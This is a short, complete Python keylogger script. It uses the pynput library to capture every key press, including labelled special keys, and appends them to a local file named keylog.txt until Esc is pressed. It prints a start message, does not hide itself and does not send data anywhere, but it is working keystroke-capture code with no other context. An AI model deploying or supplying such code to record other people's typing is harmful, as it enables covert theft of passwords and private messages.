from pynput import keyboard

log_file = "keylog.txt"

def on_press(key):
    try:
        with open(log_file, "a") as f:
            f.write(key.char)  # Write the character
    except AttributeError:
        # Handle special keys
        with open(log_file, "a") as f:
            if key == keyboard.Key.space:
                f.write(' ')
            elif key == keyboard.Key.enter:
                f.write('\n[ENTER]\n')
            elif key == keyboard.Key.backspace:
                f.write('[BACKSPACE]')
            elif key == keyboard.Key.tab:
                f.write('[TAB]')
            else:
                f.write(f'[{key.name.upper()}]')

def on_release(key):
    # Stop listener with ESC key
    if key == keyboard.Key.esc:
        return False

if __name__ == "__main__":
    print("Keylogger started. Press ESC to stop.")
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
